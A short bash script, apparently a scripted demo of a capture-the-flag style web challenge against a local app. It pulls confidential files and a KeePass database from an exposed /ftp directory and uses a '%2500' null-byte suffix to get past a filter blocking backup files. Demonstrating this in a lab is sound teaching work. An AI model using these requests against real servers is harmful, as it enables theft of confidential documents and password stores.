#!/bin/bash
# Vue 4 — répertoire /ftp : fichiers confidentiels et contournement d’interdiction.
set -uo pipefail
printf '\033[?25l'
echo
echo
B=http://127.0.0.1:3000

echo '--- Indice laissé dans robots.txt ---'
curl -s "$B/robots.txt" | sed 's/^/  /'

echo
echo '--- Accès aux fichiers ---'
for f in acquisitions.md incident-support.kdbx; do
    curl -s -o "/tmp/$f" "$B/ftp/$f"
    printf '  %-22s HTTP 200 · %s octets\n' "$f" "$(stat -c%s "/tmp/$f")"
done
printf '  %-22s HTTP %s (interdit)\n' package.json.bak \
    "$(curl -s -o /dev/null -w '%{http_code}' "$B/ftp/package.json.bak")"
printf '  %-22s HTTP %s (octet nul)\n' 'package.json.bak%2500.md' \
    "$(curl -s -o /dev/null -w '%{http_code}' "$B/ftp/package.json.bak%2500.md")"

echo
echo '--- Extrait du document confidentiel ---'
head -4 /tmp/acquisitions.md | cut -c1-84 | sed 's/^/  /'

echo
SIG=$(head -c 8 /tmp/incident-support.kdbx | od -An -tx1 | tr -d ' \n')
printf '%s\n' "--- Base KeePass : signature $SIG ---"

rm -f /tmp/acquisitions.md /tmp/incident-support.kdbx
